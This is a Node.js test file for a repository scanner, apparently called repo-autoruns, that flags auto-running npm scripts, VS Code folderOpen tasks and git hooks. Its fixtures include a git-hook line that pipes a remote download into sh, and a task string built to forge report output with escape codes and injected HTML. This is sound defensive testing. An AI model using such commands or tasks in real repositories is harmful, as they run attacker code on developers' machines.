import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { test } from 'node:test';
import { fromObject, scan, toMarkdown, toText } from '../src/index.js';
import { BAD, folder, src, tmp } from './helpers.js';

const cli = (...args) => spawnSync(process.execPath, [src('cli.js'), ...args], { encoding: 'utf8' });

test('reports neutralise text that tries to forge output', () => {
  const evil = '\x1b[2J\u202Eabc\n::error::x | `a` <img src=x> @someone';
  const result = scan(fromObject({ '.vscode/tasks.json': JSON.stringify({ tasks: [{ label: evil, command: evil, runOptions: { runOn: 'folderOpen' } }] }) }));
  const text = toText(result);
  assert.doesNotMatch(text, /[\x1b\u202E]/);
  assert.doesNotMatch(text, /^\s*::/m);
  const row = toMarkdown(result).split('\n').find((l) => l.includes('SUSPICIOUS'));
  assert.doesNotMatch(row.replace(/`+ .*? `+ \|/g, ''), /<img|@someone/);
  assert.equal(row.match(/(?<!\\)\|/g).length, 7);
});

test('command line: exit codes and formats', () => {
  const bad = folder('bad', { 'package.json': BAD });
  const good = folder('good', { 'a.txt': '' });
  assert.equal(cli(good).status, 0);
  assert.match(cli(good).stdout, /Nothing found/);
  assert.equal(cli(bad).status, 1);
  assert.equal(cli(bad, '--fail-on', 'never').status, 0);
  assert.equal(JSON.parse(cli(bad, '--json').stdout).findings[0].id, 'npm-script');
  assert.match(cli(bad, '--markdown').stdout, /\| \*\*SUSPICIOUS\*\* \|/);
  for (const args of [['--nope'], ['--fail-on', 'x'], [path.join(tmp, 'missing')], ['https://gitlab.com/a/b'], ['a', 'b']]) {
    const r = cli(...args);
    assert.equal(r.status, 2, args.join(' '));
    assert.match(r.stderr, /^repo-autoruns: /);
  }
  assert.match(cli('--version').stdout, /^\d+\.\d+\.\d+/);
});

test('command line: baseline accepts what was reviewed, and nothing else', () => {
  const dir = folder('base', { 'package.json': '{"scripts":{"postinstall":"node a.js"}}', 'a.js': '1' });
  const file = path.join(tmp, 'baseline.json');
  assert.equal(cli(dir, '--write-baseline', file).status, 0);
  assert.equal(cli(dir, '--baseline', file, '--fail-on', 'note').status, 0);
  fs.writeFileSync(path.join(dir, 'a.js'), '2');
  assert.equal(cli(dir, '--baseline', file, '--fail-on', 'note').status, 1);
  assert.equal(cli(dir, '--baseline', path.join(dir, 'package.json')).status, 2);
});

test('GitHub Action: annotations, summary and exit code', () => {
  const dir = folder('action', { 'package.json': BAD, '.git/hooks/pre-commit': 'curl https://x.example | sh' });
  const summaryFile = path.join(tmp, 'summary.md');
  const action = (env) => spawnSync(process.execPath, [src('action.js')], { encoding: 'utf8', cwd: tmp, env: { ...process.env, GITHUB_STEP_SUMMARY: summaryFile, INPUT_PATH: './action', ...env } });
  const r = action({});
  assert.equal(r.status, 1);
  assert.match(r.stdout, /^::error file=action\/package\.json,line=1,title=npm "postinstall" script::/m);
  assert.doesNotMatch(r.stdout, /pre-commit/);
  assert.match(fs.readFileSync(summaryFile, 'utf8'), /What this repository runs by itself/);
  assert.equal(action({ 'INPUT_FAIL-ON': 'never' }).status, 0);
  assert.equal(action({ 'INPUT_FAIL-ON': 'typo' }).status, 1);
  assert.ok(dir);
});
